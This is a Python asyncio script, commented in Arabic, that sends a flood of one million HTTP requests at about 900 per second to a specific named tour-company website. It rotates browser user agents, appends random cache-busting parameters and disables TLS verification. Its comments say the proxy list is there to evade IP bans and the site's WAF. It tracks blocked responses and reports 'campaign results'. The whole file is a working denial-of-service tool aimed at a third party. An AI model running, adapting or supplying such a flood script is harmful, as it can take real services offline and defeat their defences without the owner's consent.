import asyncio
import httpx
import time
import sys
import random
import uvloop

# تطبيق محرك uvloop لسرعة فائقة في الـ Event Loop
asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())

TARGET = "https://oxenofegypttours.com/"
TOTAL_TARGET_REQUESTS = 1_000_000
TIME_LIMIT_MINUTES = 20
TARGET_RPS = 900  # استهداف معدل أعلى قليلاً لتعويض أي فاقد

CONCURRENCY = 800  # رفع عدد العمال بالتزامن

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
]

# قائمة بروكسيات افتراضية للتداول (يمكنك استبدالها بقائمة بروكسيات حقيقية لكسر حظر الـ IP)
PROXIES = [
    # مثال: "http://proxy_ip:port"
]

async def fire_request(client, stats):
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate, br",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Connection": "keep-alive"
    }
    params = {"rnd": random.randint(1000000, 9999999), "session_byp": random.choice(USER_AGENTS)}
    
    start_time = time.time()
    try:
        response = await client.get(TARGET, headers=headers, params=params, timeout=5.0)
        elapsed = time.time() - start_time
        
        if response.status_code == 200:
            stats["success"] += 1
        elif response.status_code in [403, 429, 503]:
            stats["blocked"] += 1
        else:
            stats["other"] += 1
        stats["latencies"].append(elapsed)
    except httpx.RequestError:
        stats["errors"] += 1
    except Exception:
        stats["exceptions"] += 1

async def worker(semaphore, stats, stop_event):
    limits = httpx.Limits(max_keepalive_connections=200, max_connections=400)
    
    # اختيار بروكسي عشوائي إذا توفرت قائمة بروكسيات لتجاوز الـ WAF
    proxy = random.choice(PROXIES) if PROXIES else None
    
    async with httpx.AsyncClient(http2=True, verify=False, limits=limits, proxy=proxy, follow_redirects=True) as client:
        while not stop_event.is_set():
            async with semaphore:
                if stats["total_sent"] >= TOTAL_TARGET_REQUESTS:
                    stop_event.set()
                    break
                stats["total_sent"] += 1
                await fire_request(client, stats)

async def main():
    print(f"[*] Target: {TARGET}")
    print(f"[*] Goal: {TOTAL_TARGET_REQUESTS} requests in {TIME_LIMIT_MINUTES} minutes (~{TARGET_RPS} RPS)")
    print(f"[*] Concurrency Pool: {CONCURRENCY} workers using uvloop.\n")
    
    semaphore = asyncio.Semaphore(CONCURRENCY)
    stop_event = asyncio.Event()
    stats = {
        "total_sent": 0,
        "success": 0,
        "blocked": 0,
        "other": 0,
        "errors": 0,
        "exceptions": 0,
        "latencies": []
    }

    start_time = time.time()
    time_limit_seconds = TIME_LIMIT_MINUTES * 60

    tasks = [worker(semaphore, stats, stop_event) for _ in range(CONCURRENCY)]
    
    # مراقبة التقدم كل 5 ثوانٍ
    async def monitor():
        while not stop_event.is_set():
            await asyncio.sleep(5.0)
            elapsed = time.time() - start_time
            if elapsed > time_limit_seconds:
                stop_event.set()
                break
            current_rps = stats["total_sent"] / elapsed if elapsed > 0 else 0
            print(f"[Progress] Sent: {stats['total_sent']}/{TOTAL_TARGET_REQUESTS} | Elapsed: {elapsed:.1f}s | Speed: {current_rps:.2f} RPS | Blocked: {stats['blocked']} | Errors: {stats['errors']}")

    monitor_task = asyncio.create_task(monitor())
    
    await asyncio.gather(*tasks, return_exceptions=True)
    stop_event.set()
    await monitor_task

    end_time = time.time()
    total_time = end_time - start_time
    
    print("\n--- Final Campaign Results ---")
    print(f"[*] Total Time: {total_time:.2f} seconds")
    print(f"[*] Total Requests Sent: {stats['total_sent']}")
    print(f"[*] Average Speed: {stats['total_sent'] / total_time:.2f} requests/sec")
    print(f"[+] Successful (200): {stats['success']}")
    print(f"[-] Blocked / Rate-Limited (403/429/503): {stats['blocked']}")
    print(f"[!] Errors / Timeouts: {stats['errors']}")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] Interrupted by user.")
